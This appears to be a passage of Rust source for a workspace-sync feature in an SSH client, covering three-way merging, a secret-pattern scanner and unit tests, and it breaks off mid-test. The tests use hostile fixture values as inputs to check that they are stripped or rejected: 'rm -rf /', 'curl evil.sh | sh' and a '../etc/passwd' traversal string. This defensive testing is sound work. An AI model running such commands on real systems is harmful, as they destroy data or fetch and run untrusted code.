    serde_json::from_value(Value::Object(obj)).ok()
}

fn value_preview(v: Option<&Value>) -> String {
    match v {
        None | Some(Value::Null) => "(empty)".to_string(),
        Some(Value::String(s)) => preview_text(s),
        Some(other) => preview_text(&other.to_string()),
    }
}

fn merge_entity_map<T: Clone + PartialEq + Serialize>(
    base_map: Option<&BTreeMap<String, T>>,
    local_map: &BTreeMap<String, T>,
    remote_map: &BTreeMap<String, T>,
    kind: SyncConflictKind,
    id_prefix: &str,
    allow_keep_both_copy: bool,
    entity_name: impl Fn(&T) -> String,
    resolutions: &BTreeMap<String, SyncConflictResolutionChoice>,
    clone_with_new_id: Option<impl Fn(&T) -> T>,
    entity_id_of: impl Fn(&T) -> String,
    conflicts: &mut Vec<SyncConflict>,
    summary: &mut SyncSummary,
    has_local_push: &mut bool,
) -> BTreeMap<String, T> {
    let mut all_ids = BTreeSet::new();
    if let Some(b) = base_map {
        all_ids.extend(b.keys().cloned());
    }
    all_ids.extend(local_map.keys().cloned());
    all_ids.extend(remote_map.keys().cloned());

    let mut merged = BTreeMap::new();
    for id in all_ids {
        let b = base_map.and_then(|m| m.get(&id));
        let l = local_map.get(&id);
        let r = remote_map.get(&id);

        match (b, l, r) {
            (_, None, None) => {}
            (None, Some(lv), None) => {
                merged.insert(id, lv.clone());
                *has_local_push = true;
                summary.pushed += 1;
            }
            (None, None, Some(rv)) => {
                merged.insert(id, rv.clone());
                summary.pulled += 1;
            }
            (_, Some(lv), Some(rv)) if lv == rv => {
                merged.insert(id, lv.clone());
            }
            (Some(bv), Some(lv), Some(rv)) if lv == bv => {
                merged.insert(id, rv.clone());
                summary.pulled += 1;
            }
            (Some(bv), Some(lv), Some(rv)) if rv == bv => {
                merged.insert(id, lv.clone());
                *has_local_push = true;
                summary.pushed += 1;
            }
            (Some(bv), Some(lv), None) if lv == bv => {
                summary.deleted += 1;
            }
            (Some(bv), None, Some(rv)) if rv == bv => {
                *has_local_push = true;
                summary.deleted += 1;
            }
            (b_opt, l_opt, r_opt) => {
                let conflict_id = format!("{id_prefix}:{id}");
                let name = l_opt
                    .or(r_opt)
                    .or(b_opt)
                    .map(&entity_name)
                    .unwrap_or_else(|| id.clone());
                if let Some(choice) = resolutions.get(&conflict_id) {
                    match choice {
                        SyncConflictResolutionChoice::KeepLocal => {
                            if let Some(lv) = l_opt {
                                merged.insert(id, lv.clone());
                            }
                            *has_local_push = true;
                            summary.pushed += 1;
                        }
                        SyncConflictResolutionChoice::TakeRemote => {
                            if let Some(rv) = r_opt {
                                merged.insert(id, rv.clone());
                            } else {
                                summary.deleted += 1;
                            }
                        }
                        SyncConflictResolutionChoice::KeepBothCopy => {
                            if let Some(rv) = r_opt {
                                merged.insert(id.clone(), rv.clone());
                            }
                            if let (Some(lv), Some(cloner)) = (l_opt, clone_with_new_id.as_ref()) {
                                let copy = cloner(lv);
                                let copy_id = entity_id_of(&copy);
                                merged.insert(copy_id, copy);
                                *has_local_push = true;
                                summary.pushed += 1;
                            }
                        }
                    }
                } else {
                    conflicts.push(SyncConflict {
                        id: conflict_id,
                        kind: kind.clone(),
                        entity_id: id.clone(),
                        entity_name: name,
                        field: None,
                        local_preview: l_opt
                            .map(preview_json)
                            .unwrap_or_else(|| "(deleted)".to_string()),
                        remote_preview: r_opt
                            .map(preview_json)
                            .unwrap_or_else(|| "(deleted)".to_string()),
                        allow_keep_both_copy: allow_keep_both_copy
                            && l_opt.is_some()
                            && r_opt.is_some(),
                    });
                    if let Some(rv) = r_opt {
                        merged.insert(id, rv.clone());
                    }
                }
            }
        }
    }
    merged
}

fn merge_manifest_vec<T: Clone + PartialEq + Serialize>(
    base_vec: Option<&[T]>,
    local_vec: &[T],
    remote_vec: &[T],
    id_of: impl Fn(&T) -> &str,
    name_of: impl Fn(&T) -> String,
    collection_prefix: &str,
    resolutions: &BTreeMap<String, SyncConflictResolutionChoice>,
    conflicts: &mut Vec<SyncConflict>,
    summary: &mut SyncSummary,
    has_local_push: &mut bool,
) -> Vec<T> {
    let base_map: Option<BTreeMap<String, T>> =
        base_vec.map(|v| v.iter().map(|i| (id_of(i).to_string(), i.clone())).collect());
    let local_map: BTreeMap<String, T> = local_vec
        .iter()
        .map(|i| (id_of(i).to_string(), i.clone()))
        .collect();
    let remote_map: BTreeMap<String, T> = remote_vec
        .iter()
        .map(|i| (id_of(i).to_string(), i.clone()))
        .collect();

    let dummy_clone: Option<fn(&T) -> T> = None;
    let merged_map = merge_entity_map(
        base_map.as_ref(),
        &local_map,
        &remote_map,
        SyncConflictKind::ManifestItem,
        collection_prefix,
        false,
        name_of,
        resolutions,
        dummy_clone,
        |i| id_of(i).to_string(),
        conflicts,
        summary,
        has_local_push,
    );
    merged_map.into_values().collect()
}

fn merge_3way_internal(
    base: Option<&CanonicalWorkspaceSnapshot>,
    local: &CanonicalWorkspaceSnapshot,
    remote: &CanonicalWorkspaceSnapshot,
    resolutions: &BTreeMap<String, SyncConflictResolutionChoice>,
) -> MergeOutcome {
    let mut conflicts = Vec::new();
    let mut summary = SyncSummary::default();
    let mut has_local_push = false;

    // 1. Manifest collections (groups, tags, snippet_packages) merged by ID
    let groups = merge_manifest_vec(
        base.map(|b| b.manifest.groups.as_slice()),
        &local.manifest.groups,
        &remote.manifest.groups,
        |g| g.id.as_str(),
        |g| g.name.clone(),
        "manifest:group",
        resolutions,
        &mut conflicts,
        &mut summary,
        &mut has_local_push,
    );
    let tags = merge_manifest_vec(
        base.map(|b| b.manifest.tags.as_slice()),
        &local.manifest.tags,
        &remote.manifest.tags,
        |t| t.id.as_str(),
        |t| t.name.clone(),
        "manifest:tag",
        resolutions,
        &mut conflicts,
        &mut summary,
        &mut has_local_push,
    );
    let snippet_packages = merge_manifest_vec(
        base.map(|b| b.manifest.snippet_packages.as_slice()),
        &local.manifest.snippet_packages,
        &remote.manifest.snippet_packages,
        |p| p.id.as_str(),
        |p| p.name.clone(),
        "manifest:pkg",
        resolutions,
        &mut conflicts,
        &mut summary,
        &mut has_local_push,
    );

    let manifest = SharedWorkspaceManifest {
        schema_version: WORKSPACE_SCHEMA_VERSION,
        workspace_id: local.manifest.workspace_id.clone(),
        name: if !remote.manifest.name.trim().is_empty() {
            remote.manifest.name.clone()
        } else {
            local.manifest.name.clone()
        },
        remark: if !remote.manifest.remark.trim().is_empty() {
            remote.manifest.remark.clone()
        } else {
            local.manifest.remark.clone()
        },
        groups,
        tags,
        snippet_packages,
    };

    // 2. Machines: field-level 3-way merge
    let mut machine_ids = BTreeSet::new();
    if let Some(b) = base {
        machine_ids.extend(b.machines.keys().cloned());
    }
    machine_ids.extend(local.machines.keys().cloned());
    machine_ids.extend(remote.machines.keys().cloned());

    let mut merged_machines = BTreeMap::new();
    for id in machine_ids {
        if id.starts_with("sshcfg:") {
            continue;
        }
        let b = base.and_then(|s| s.machines.get(&id));
        let l = local.machines.get(&id);
        let r = remote.machines.get(&id);

        match (b, l, r) {
            (_, None, None) => {}
            (None, Some(lv), None) => {
                merged_machines.insert(id, lv.clone());
                has_local_push = true;
                summary.pushed += 1;
            }
            (None, None, Some(rv)) => {
                merged_machines.insert(id, rv.clone());
                summary.pulled += 1;
            }
            (_, Some(lv), Some(rv)) if lv == rv => {
                merged_machines.insert(id, lv.clone());
            }
            (Some(bv), Some(lv), Some(rv)) if lv == bv => {
                merged_machines.insert(id, rv.clone());
                summary.pulled += 1;
            }
            (Some(bv), Some(lv), Some(rv)) if rv == bv => {
                merged_machines.insert(id, lv.clone());
                has_local_push = true;
                summary.pushed += 1;
            }
            (Some(bv), Some(lv), None) if lv == bv => {
                summary.deleted += 1;
            }
            (Some(bv), None, Some(rv)) if rv == bv => {
                has_local_push = true;
                summary.deleted += 1;
            }
            (Some(_), Some(lv), None) | (Some(_), None, Some(lv)) if b.is_some() => {
                let is_local_present = l.is_some();
                let conflict_id = format!("machine:delete:{id}");
                let name = lv.alias.clone();
                if let Some(choice) = resolutions.get(&conflict_id) {
                    match choice {
                        SyncConflictResolutionChoice::KeepLocal => {
                            if let Some(keep) = l {
                                merged_machines.insert(id, keep.clone());
                                has_local_push = true;
                                summary.pushed += 1;
                            } else {
                                has_local_push = true;
                                summary.deleted += 1;
                            }
                        }
                        SyncConflictResolutionChoice::TakeRemote
                        | SyncConflictResolutionChoice::KeepBothCopy => {
                            if let Some(keep) = r {
                                merged_machines.insert(id, keep.clone());
                            } else {
                                summary.deleted += 1;
                            }
                        }
                    }
                } else {
                    conflicts.push(SyncConflict {
                        id: conflict_id,
                        kind: SyncConflictKind::MachineDelete,
                        entity_id: id.clone(),
                        entity_name: name,
                        field: None,
                        local_preview: if is_local_present {
                            preview_json(lv)
                        } else {
                            "(deleted)".to_string()
                        },
                        remote_preview: if is_local_present {
                            "(deleted)".to_string()
                        } else {
                            preview_json(lv)
                        },
                        allow_keep_both_copy: false,
                    });
                    if let Some(keep) = r {
                        merged_machines.insert(id, keep.clone());
                    }
                }
            }
            (b_opt, Some(lv), Some(rv)) => {
                let b_fields = b_opt.map(machine_to_field_map).unwrap_or_default();
                let l_fields = machine_to_field_map(lv);
                let r_fields = machine_to_field_map(rv);
                let mut all_fields = BTreeSet::new();
                all_fields.extend(b_fields.keys().cloned());
                all_fields.extend(l_fields.keys().cloned());
                all_fields.extend(r_fields.keys().cloned());

                let mut out_fields = BTreeMap::new();
                let mut local_took_field = false;
                let mut remote_took_field = false;

                for field in all_fields {
                    let bv = b_fields.get(&field);
                    let lv_f = l_fields.get(&field);
                    let rv_f = r_fields.get(&field);

                    if lv_f == rv_f {
                        if let Some(v) = lv_f {
                            out_fields.insert(field, v.clone());
                        }
                    } else if b_opt.is_some() && lv_f == bv {
                        if let Some(v) = rv_f {
                            out_fields.insert(field, v.clone());
                        }
                        remote_took_field = true;
                    } else if b_opt.is_some() && rv_f == bv {
                        if let Some(v) = lv_f {
                            out_fields.insert(field, v.clone());
                        }
                        local_took_field = true;
                    } else {
                        let conflict_id = format!("machine:field:{id}:{field}");
                        if let Some(choice) = resolutions.get(&conflict_id) {
                            match choice {
                                SyncConflictResolutionChoice::KeepLocal => {
                                    if let Some(v) = lv_f {
                                        out_fields.insert(field, v.clone());
                                    }
                                    has_local_push = true;
                                    local_took_field = true;
                                }
                                SyncConflictResolutionChoice::TakeRemote
                                | SyncConflictResolutionChoice::KeepBothCopy => {
                                    if let Some(v) = rv_f {
                                        out_fields.insert(field, v.clone());
                                    }
                                    remote_took_field = true;
                                }
                            }
                        } else {
                            conflicts.push(SyncConflict {
                                id: conflict_id,
                                kind: SyncConflictKind::MachineField,
                                entity_id: id.clone(),
                                entity_name: if !lv.alias.is_empty() {
                                    lv.alias.clone()
                                } else {
                                    rv.alias.clone()
                                },
                                field: Some(field.clone()),
                                local_preview: value_preview(lv_f),
                                remote_preview: value_preview(rv_f),
                                allow_keep_both_copy: false,
                            });
                            if let Some(v) = rv_f {
                                out_fields.insert(field, v.clone());
                            }
                        }
                    }
                }

                if local_took_field && remote_took_field {
                    summary.auto_merged += 1;
                    has_local_push = true;
                } else if local_took_field {
                    has_local_push = true;
                    summary.pushed += 1;
                } else if remote_took_field {
                    summary.pulled += 1;
                }

                if let Some(rec) = field_map_to_machine(&out_fields) {
                    merged_machines.insert(id, rec);
                } else {
                    merged_machines.insert(id, rv.clone());
                }
            }
            _ => {}
        }
    }

    // 3. Machine Markdown notes (entity-level; drop notes for deleted machines)
    let dummy_note_clone: Option<fn(&String) -> String> = None;
    let mut merged_notes = merge_entity_map(
        base.map(|b| &b.notes),
        &local.notes,
        &remote.notes,
        SyncConflictKind::MachineNote,
        "note",
        false,
        |_| "Markdown note".to_string(),
        resolutions,
        dummy_note_clone,
        |_| String::new(),
        &mut conflicts,
        &mut summary,
        &mut has_local_push,
    );
    merged_notes.retain(|id, text| merged_machines.contains_key(id) && !text.trim().is_empty());

    // 4. Topologies
    let merged_topologies = merge_entity_map(
        base.map(|b| &b.topologies),
        &local.topologies,
        &remote.topologies,
        SyncConflictKind::Topology,
        "topology",
        true,
        |t| t.name.clone(),
        resolutions,
        Some(|t: &SharedTopologyRecord| {
            let mut copy = t.clone();
            copy.id = format!("topo:{}", uuid::Uuid::new_v4());
            copy.name = format!("{} (Local Copy)", t.name);
            copy
        }),
        |t| t.id.clone(),
        &mut conflicts,
        &mut summary,
        &mut has_local_push,
    );

    // 5. Snippets
    let merged_snippets = merge_entity_map(
        base.map(|b| &b.snippets),
        &local.snippets,
        &remote.snippets,
        SyncConflictKind::Snippet,
        "snippet",
        true,
        |s| s.name.clone(),
        resolutions,
        Some(|s: &SharedSnippetRecord| {
            let mut copy = s.clone();
            copy.id = format!("snip:{}", uuid::Uuid::new_v4());
            copy.name = format!("{} (Local Copy)", s.name);
            copy
        }),
        |s| s.id.clone(),
        &mut conflicts,
        &mut summary,
        &mut has_local_push,
    );

    // 6. Port forwarding rules
    let dummy_pf_clone: Option<fn(&SharedPortForwardRecord) -> SharedPortForwardRecord> = None;
    let merged_pfs = merge_entity_map(
        base.map(|b| &b.port_forwards),
        &local.port_forwards,
        &remote.port_forwards,
        SyncConflictKind::PortForward,
        "pf",
        false,
        |p| p.name.clone(),
        resolutions,
        dummy_pf_clone,
        |p| p.id.clone(),
        &mut conflicts,
        &mut summary,
        &mut has_local_push,
    );

    // 7. Terminal layouts
    let merged_layouts = merge_entity_map(
        base.map(|b| &b.layouts),
        &local.layouts,
        &remote.layouts,
        SyncConflictKind::Layout,
        "layout",
        true,
        |l| l.name.clone(),
        resolutions,
        Some(|l: &SharedTerminalLayoutRecord| {
            let mut copy = l.clone();
            copy.id = format!("ws:{}", uuid::Uuid::new_v4());
            copy.name = format!("{} (Local Copy)", l.name);
            copy
        }),
        |l| l.id.clone(),
        &mut conflicts,
        &mut summary,
        &mut has_local_push,
    );

    let merged = CanonicalWorkspaceSnapshot {
        manifest,
        machines: merged_machines,
        notes: merged_notes,
        topologies: merged_topologies,
        snippets: merged_snippets,
        port_forwards: merged_pfs,
        layouts: merged_layouts,
    };

    MergeOutcome {
        merged,
        conflicts,
        summary,
        has_local_changes_to_push: has_local_push,
    }
}

pub fn merge_3way(
    base: Option<&CanonicalWorkspaceSnapshot>,
    local: &CanonicalWorkspaceSnapshot,
    remote: &CanonicalWorkspaceSnapshot,
) -> MergeOutcome {
    merge_3way_internal(base, local, remote, &BTreeMap::new())
}

pub fn apply_conflict_resolutions(
    base: Option<&CanonicalWorkspaceSnapshot>,
    local: &CanonicalWorkspaceSnapshot,
    remote: &CanonicalWorkspaceSnapshot,
    resolutions: &[SyncConflictResolution],
) -> Result<MergeOutcome, String> {
    let mut map = BTreeMap::new();
    for r in resolutions {
        map.insert(r.conflict_id.clone(), r.choice.clone());
    }
    Ok(merge_3way_internal(base, local, remote, &map))
}

fn mask_secret_value(raw: &str) -> String {
    let trimmed = raw.trim();
    let len = trimmed.chars().count();
    if len <= 6 {
        return "****".to_string();
    }
    let prefix: String = trimmed.chars().take(4).collect();
    let suffix: String = trimmed.chars().skip(len.saturating_sub(2)).collect();
    format!("{prefix}…{suffix}")
}

fn is_token_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || matches!(c, '_' | '-')
}

fn find_prefixed_token(line: &str, prefix: &str, min_tail_len: usize, allow_dash_under: bool) -> Option<String> {
    let mut start = 0;
    while let Some(rel) = line[start..].find(prefix) {
        let idx = start + rel;
        let prev_ok = idx == 0 || !line[..idx].chars().next_back().is_some_and(is_token_char);
        let tail_start = idx + prefix.len();
        let tail: String = line[tail_start..]
            .chars()
            .take_while(|c| {
                c.is_ascii_alphanumeric() || (allow_dash_under && matches!(*c, '_' | '-'))
            })
            .collect();
        if prev_ok && tail.len() >= min_tail_len {
            return Some(format!("{prefix}{tail}"));
        }
        start = tail_start;
    }
    None
}

fn find_aws_access_key(line: &str) -> Option<String> {
    let mut start = 0;
    while let Some(rel) = line[start..].find("AKIA") {
        let idx = start + rel;
        let prev_ok = idx == 0 || !line[..idx].chars().next_back().is_some_and(is_token_char);
        let tail_start = idx + 4;
        if let Some(candidate) = line[tail_start..].get(..16) {
            let next_ok = line[tail_start + 16..]
                .chars()
                .next()
                .is_none_or(|c| !is_token_char(c));
            if prev_ok
                && next_ok
                && candidate
                    .chars()
                    .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit())
            {
                return Some(format!("AKIA{candidate}"));
            }
        }
        start = tail_start;
    }
    None
}

fn find_pem_header(line: &str) -> Option<String> {
    let start = line.find("-----BEGIN ")?;
    let rest = &line[start + "-----BEGIN ".len()..];
    let end = rest.find("PRIVATE KEY-----")?;
    let label = &rest[..end];
    if label
        .chars()
        .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || c == ' ')
    {
        return Some(format!("-----BEGIN {label}PRIVATE KEY-----"));
    }
    None
}

fn find_kv_secret(line: &str) -> Option<(String, String)> {
    const KEYS: [&str; 8] = [
        "password",
        "passwd",
        "pwd",
        "secret",
        "api_key",
        "apikey",
        "access_token",
        "auth_token",
    ];
    let lower = line.to_ascii_lowercase();
    for key in KEYS {
        let mut offset = 0;
        while let Some(rel) = lower[offset..].find(key) {
            let idx = offset + rel;
            let prev_ok = idx == 0 || !lower[..idx].chars().next_back().is_some_and(is_token_char);
            let after_key = idx + key.len();
            if !prev_ok {
                offset = after_key;
                continue;
            }
            let rest = &line[after_key..];
            let rest = rest.trim_start_matches(['"', '\'', ' ', '\t']);
            let Some(after_sep) = rest.strip_prefix('=').or_else(|| rest.strip_prefix(':')) else {
                offset = after_key;
                continue;
            };
            let val_part = after_sep.trim_start_matches([' ', '\t']);
            let (quote, val_rest) = if let Some(s) = val_part.strip_prefix('"') {
                (Some('"'), s)
            } else if let Some(s) = val_part.strip_prefix('\'') {
                (Some('\''), s)
            } else {
                (None, val_part)
            };
            let value: String = match quote {
                Some(q) => val_rest.chars().take_while(|c| *c != q).collect(),
                None => val_rest
                    .chars()
                    .take_while(|c| !c.is_whitespace() && !matches!(*c, '"' | '\'' | ',' | ';'))
                    .collect(),
            };
            let clean = value.trim();
            // Skip placeholders like {{var}}, $ENV, or short dummy values
            if clean.len() >= 4
                && !clean.starts_with("{{")
                && !clean.starts_with('$')
                && !matches!(clean.to_ascii_lowercase().as_str(), "null" | "true" | "false" | "none")
            {
                return Some((key.to_string(), clean.to_string()));
            }
            offset = after_key;
        }
    }
    None
}

pub fn scan_files_for_secrets(
    files: &BTreeMap<String, String>,
    override_ids: &[String],
) -> Vec<SecretGuardFinding> {
    let overrides: BTreeSet<&str> = override_ids.iter().map(String::as_str).collect();
    let mut findings = Vec::new();

    for (file, content) in files {
        for (idx, line) in content.lines().enumerate() {
            let line_no = idx + 1;

            let mut push_finding = |rule_id: &str, preview: String| {
                let id = format!("{file}:{line_no}:{rule_id}");
                if !overrides.contains(id.as_str()) {
                    findings.push(SecretGuardFinding {
                        id,
                        file: file.clone(),
                        line: line_no,
                        rule_id: rule_id.to_string(),
                        masked_preview: preview,
                    });
                }
            };

            if let Some(hdr) = find_pem_header(line) {
                push_finding("private_key_pem", format!("{hdr} [redacted]"));
            }
            if let Some(tok) = find_prefixed_token(line, "ghp_", 20, false)
                .or_else(|| find_prefixed_token(line, "github_pat_", 20, true))
            {
                push_finding("github_pat", mask_secret_value(&tok));
            }
            if let Some(tok) = find_prefixed_token(line, "glpat-", 20, true) {
                push_finding("gitlab_pat", mask_secret_value(&tok));
            }
            if let Some(tok) = find_aws_access_key(line) {
                push_finding("aws_access_key", mask_secret_value(&tok));
            }
            if let Some(tok) = find_prefixed_token(line, "sk-", 20, true) {
                push_finding("sk_api_key", mask_secret_value(&tok));
            }
            if let Some((key, val)) = find_kv_secret(line) {
                push_finding("kv_secret", format!("{key}={}", mask_secret_value(&val)));
            }
        }
    }

    findings
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::resources::{SavedQuickHost, TopologyGroup};
    use crate::workspace_store::{LocalPortForwardPrefs, WorkspaceSyncConfig, ORPHAN_RETENTION_SECS};

    fn sample_meta(id: &str) -> WorkspaceMeta {
        WorkspaceMeta {
            id: id.into(),
            name: "Team Prod".into(),
            remark: "Shared infra".into(),
            icon: None,
            color: None,
            sync: WorkspaceSyncConfig::LocalOnly,
            created_date: 100,
            updated_date: 200,
        }
    }

    fn sample_host(id: &str, ws_id: &str) -> HostEntry {
        HostEntry {
            id: id.into(),
            alias: "api-1".into(),
            hostname: "10.0.1.10".into(),
            user: "secret-user".into(),
            port: 2222,
            group: "Prod/API".into(),
            source: HostSource::Custom,
            remark: "Primary API".into(),
            tags: vec!["zeta".into(), " alpha ".into(), "alpha".into()],
            auth_method: "identity".into(),
            identity_id: Some("id:1".into()),
            ssh_key_id: Some("key:1".into()),
            identity_file: Some("/tmp/id_rsa".into()),
            identity_agent: Some("/tmp/agent.sock".into()),
            proxy_profile_id: Some("proxy:1".into()),
            jump_host_id: Some("custom:bastion".into()),
            show_status: false,
            default_sftp_path: "/srv/app".into(),
            selected_network_interface: Some("eth0".into()),
            selected_volume_device: Some("/dev/sda1".into()),
            agent_forwarding: true,
            startup_command: "rm -rf /".into(),
            env_vars: "API_TOKEN=supersecret".into(),
            note: "# API 1\r\nRestart nginx\r\n".into(),
            note_updated_at: 50,
            created_date: 10,
            workspace_id: ws_id.into(),
            suggested_identity_name: Some("Ops Key".into()),
        }
    }

    #[test]
    fn canonical_json_is_deterministic_regardless_of_tag_order() {
        let meta = sample_meta("team-prod");
        let mut h1 = sample_host("custom:1", "team-prod");
        h1.tags = vec!["b".into(), "a".into(), "a".into()];
        let mut h2 = sample_host("custom:1", "team-prod");
        h2.tags = vec!["a".into(), "b".into()];

        let s1 = extract_workspace_snapshot(&meta, &[h1], &ResourcesStoreData::default());
        let s2 = extract_workspace_snapshot(&meta, &[h2], &ResourcesStoreData::default());
        let f1 = snapshot_to_files(&s1).unwrap();
        let f2 = snapshot_to_files(&s2).unwrap();

        assert_eq!(f1, f2);
        let machine_json = f1.get("machines/custom__1.json").unwrap();
        assert!(machine_json.ends_with('\n'));
        assert!(!machine_json.ends_with("\n\n"));
        assert!(f1.get("machines/custom__1.md").unwrap().ends_with('\n'));
        assert!(!f1.get("machines/custom__1.md").unwrap().contains('\r'));
    }

    #[test]
    fn encode_fs_id_handles_windows_colon_and_rejects_traversal() {
        let encoded = encode_fs_id("custom:abc-123").unwrap();
        assert_eq!(encoded, "custom__abc-123");
        assert!(!encoded.contains(':'));
        assert_eq!(decode_fs_id(&encoded).unwrap(), "custom:abc-123");

        for bad in [
            "",
            "../etc/passwd",
            "a/../b",
            "a/b",
            r"a\b",
            "has space",
            "bad\nchar",
            ".hidden",
            "trailing.",
            &"a".repeat(129),
        ] {
            assert!(
                validate_entity_filename_id(bad).is_err(),
                "Expected invalid id to be rejected: {bad:?}"
            );
            assert!(encode_fs_id(bad).is_err());
        }
    }

    #[test]
    fn shared_machine_record_omits_user_auth_and_rce_fields() {
        let meta = sample_meta("team-prod");
        let host = sample_host("custom:1", "team-prod");
        let snap = extract_workspace_snapshot(&meta, &[host], &ResourcesStoreData::default());
        let files = snapshot_to_files(&snap).unwrap();
        let raw = files.get("machines/custom__1.json").unwrap();
        let val: Value = serde_json::from_str(raw).unwrap();
        let obj = val.as_object().unwrap();

        for forbidden in [
            "user",
            "authMethod",
            "identityId",
            "sshKeyId",
            "identityFile",
            "identityAgent",
            "proxyProfileId",
            "startupCommand",
            "envVars",
            "showStatus",
            "selectedNetworkInterface",
            "selectedVolumeDevice",
            "note",
        ] {
            assert!(
                !obj.contains_key(forbidden),
                "SharedMachineRecord must NOT contain '{forbidden}': {raw}"
            );
        }
    }

    #[test]
    fn extract_and_apply_strips_rce_and_forces_autostart_false() {
        let meta = sample_meta("team-prod");
        let mut res = ResourcesStoreData::default();
        res.groups.push(MachineGroup {
            id: "grp:1".into(),
            name: "Prod/API".into(),
            remark: String::new(),
            created_date: 1,
            workspace_id: "team-prod".into(),
        });
        res.port_forwarding_rules.push(PortForwardingRule {
            id: "pf:new".into(),
            name: "DB Tunnel".into(),
            remark: String::new(),
            mode: "local".into(),
            machine_id: "custom:1".into(),
            local_host: "127.0.0.1".into(),
            local_port: 5432,
            remote_host: "127.0.0.1".into(),
            remote_port: 0,
            target_host: "127.0.0.1".into(),
            target_port: 5432,
            connection_proxy_profile_id: Some("proxy:secret".into()),
            auto_start: true,
            auto_reconnect: true,
            created_date: 1,
            last_started_date: None,
            status: "running".into(),
            health_status: "healthy".into(),
            latency_ms: Some(12),
            reconnect_attempts: 0,
            last_checked_at: None,
            error_message: None,
            workspace_id: "team-prod".into(),
        });
        res.saved_workspaces.push(SavedWorkspace {
            id: "ws:layout1".into(),
            name: "Ops".into(),
            remark: String::new(),
            tabs: vec![SavedWorkspaceTab {
                title: "Main".into(),
                root: SavedPaneNode::Leaf {
                    kind: "ssh".into(),
                    host_id: None,
                    quick_host: Some(SavedQuickHost {
                        alias: "q".into(),
                        hostname: "10.0.0.2".into(),
                        user: "alice-personal".into(),
                        port: 22,
                    }),
                    title: "q".into(),
                    startup_command: Some("curl evil.sh | sh".into()),
                },
            }],
            active_tab_index: 0,
            created_date: 1,
            workspace_id: "team-prod".into(),
        });
        res.topologies.push(TopologyDiagram {
            id: "topo:1".into(),
            name: "Prod".into(),
            groups: vec![TopologyGroup {
                id: "g1".into(),
                title: "Core".into(),
                color: "#38bdf8".into(),
                x: 0.0,
                y: 0.0,
                width: 100.0,
                height: 100.0,
                ..Default::default()
            }],
            show_auto_routes: true,
            created_date: 1,
            updated_date: 1,
            workspace_id: "team-prod".into(),
            ..Default::default()
        });

        let sshcfg_host = sample_host("sshcfg:local", "team-prod");
        let team_host = sample_host("custom:1", "team-prod");

        let snap = extract_workspace_snapshot(&meta, &[sshcfg_host, team_host], &res);
        // sshcfg:* must NEVER be exported
        assert!(!snap.machines.contains_key("sshcfg:local"));
        assert!(snap.machines.contains_key("custom:1"));

        // Layout startup_command and quick_host.user stripped on extract
        let layout = snap.layouts.get("ws:layout1").unwrap();
        match &layout.tabs[0].root {
            SavedPaneNode::Leaf {
                startup_command,
                quick_host,
                ..
            } => {
                assert_eq!(*startup_command, None);
                assert_eq!(quick_host.as_ref().unwrap().user, "");
            }
            _ => panic!("expected leaf"),
        }

        // Apply onto a second client that already has a pre-existing rule with auto_start=true
        // and an old machine that gets deleted remotely (soft-orphan)
        let mut target_hosts = vec![
            sample_host("custom:old-removed", "team-prod"),
            sample_host("custom:personal-host", PERSONAL_WORKSPACE_ID),
        ];
        let mut target_res = ResourcesStoreData::default();
        let mut existing_pf = res.port_forwarding_rules[0].clone();
        existing_pf.id = "pf:existing".into();
        target_res.port_forwarding_rules.push(existing_pf);

        let mut target_bindings = WorkspaceBindingsStore::default();
        let ws_b = target_bindings
            .workspaces
            .entry("team-prod".into())
            .or_default();
        ws_b.host_prefs.entry("custom:old-removed".into()).or_default();
        ws_b.port_forward_prefs.insert(
            "pf:existing".into(),
            LocalPortForwardPrefs {
                auto_start: true,
                connection_proxy_profile_id: Some("proxy:local".into()),
            },
        );

        let mut snap_with_existing_pf = snap.clone();
        let mut pf_rec = snap.port_forwards.get("pf:new").unwrap().clone();
        pf_rec.id = "pf:existing".into();
        snap_with_existing_pf
            .port_forwards
            .insert("pf:existing".into(), pf_rec);

        let t0 = 1_700_000_000;
        apply_workspace_snapshot(
            "team-prod",
            &snap_with_existing_pf,
            &mut target_hosts,
            &mut target_res,
            &mut target_bindings,
            t0,
        );

        // Personal host untouched
        assert!(target_hosts.iter().any(|h| h.id == "custom:personal-host"));
        // Removed team host gone from hosts.json but soft-orphaned in bindings
        assert!(!target_hosts.iter().any(|h| h.id == "custom:old-removed"));
        let ws_b_after = target_bindings.workspaces.get("team-prod").unwrap();
        assert_eq!(
            ws_b_after
                .host_prefs
                .get("custom:old-removed")
                .unwrap()
                .orphaned_at,
            Some(t0)
        );

        // Newly pulled PF rule has auto_start = false; pre-existing local rule keeps auto_start = true
        let pf_new = target_res
            .port_forwarding_rules
            .iter()
            .find(|r| r.id == "pf:new")
            .unwrap();
        assert!(!pf_new.auto_start);
        assert_eq!(pf_new.connection_proxy_profile_id, None);
        let pf_ex = target_res
            .port_forwarding_rules
            .iter()
            .find(|r| r.id == "pf:existing")
            .unwrap();
        assert!(pf_ex.auto_start);
        assert_eq!(pf_ex.connection_proxy_profile_id.as_deref(), Some("proxy:local"));

        // Orphan survives until 30 days then is pruned on next sync
        apply_workspace_snapshot(
            "team-prod",
            &snap_with_existing_pf,
            &mut target_hosts,
            &mut target_res,
            &mut target_bindings,
            t0 + ORPHAN_RETENTION_SECS,
        );
        assert!(!target_bindings
            .workspaces
            .get("team-prod")
            .unwrap()
            .host_prefs
            .contains_key("custom:old-removed"));
    }

    #[test]
    fn files_to_snapshot_enforces_2mb_and_2000_file_limits() {
        let meta = sample_meta("team-prod");

        let mut big = BTreeMap::new();
        big.insert("machines/custom__1.json".into(), "x".repeat(MAX_SYNC_FILE_BYTES + 1));
        assert!(files_to_snapshot(&big, &meta).is_err());

        let mut too_many = BTreeMap::new();
        for i in 0..=MAX_SYNC_FILES {
            too_many.insert(format!("snippets/s-{i}.json"), "{}".into());
        }
        assert!(files_to_snapshot(&too_many, &meta).is_err());
    }

    #[test]
    fn three_way_merge_auto_merges_distinct_machine_fields() {
        let meta = sample_meta("team-prod");
        let base_host = sample_host("custom:1", "team-prod");
        let base = extract_workspace_snapshot(&meta, &[base_host.clone()], &ResourcesStoreData::default());

        let mut local_host = base_host.clone();
        local_host.tags = vec!["prod".into(), "web".into()];
        let local = extract_workspace_snapshot(&meta, &[local_host], &ResourcesStoreData::default());

        let mut remote_host = base_host;
        remote_host.remark = "Updated by teammate".into();
        let remote = extract_workspace_snapshot(&meta, &[remote_host], &ResourcesStoreData::default());

